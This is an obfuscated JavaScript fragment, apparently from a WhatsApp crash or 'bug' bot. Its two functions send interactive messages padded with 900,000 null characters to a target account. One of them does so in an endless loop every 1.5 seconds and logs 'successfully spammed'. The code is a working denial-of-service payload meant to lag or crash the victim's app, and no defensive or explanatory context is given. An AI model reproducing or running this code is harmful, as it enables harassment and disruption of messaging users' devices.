    }
    async function _0x4c2196(_0x4ac96a) {
      const _0x20d46d = _0x12c34f.generateMessageTag();
      const _0x36f339 = {
        interactiveResponseMessage: {
          body: {
            text: "night",
            format: "DEFAULT"
          },
          nativeFlowResponseMessage: {
            name: "galaxy_message",
            paramsJson: "{\"flow_cta\":\"" + "\0".repeat(900000) + "\"}",
            version: 3
          }
        }
      };
      await _0x12c34f.relayMessage(_0x4ac96a, _0x36f339, {
        messageId: _0x20d46d
      });
    }
    async function _0x1bd0c(_0x542b8b, _0x318c46) {
      while (true) {
        try {
          const _0xb37e1b = {
            groupStatusMessageV2: {
              message: {
                interactiveResponseMessage: {
                  body: {
                    text: "bokep",
                    format: "DEFAULT"
                  },
                  nativeFlowResponseMessage: {
                    name: "cta_VnX",
                    paramsJson: "{\"flow_cta\":\"" + "\0".repeat(900000) + "\"}}",
                    version: 3
                  }
                }
              }
            }
          };
          await _0x542b8b.relayMessage(_0x318c46, _0xb37e1b, {
            participant: {
              jid: _0x318c46
            }
          });
          console.log("dr Delay Hard successfully spammed to " + _0x318c46);
          await new Promise(_0x4c23cc => setTimeout(_0x4c23cc, 1500));
        } catch (_0x3362e7) {
          console.log("âŒ Error Strike:", _0x3362e7);
          await new Promise(_0x26ffdb => setTimeout(_0x26ffdb, 5000));
        }
      }
    }
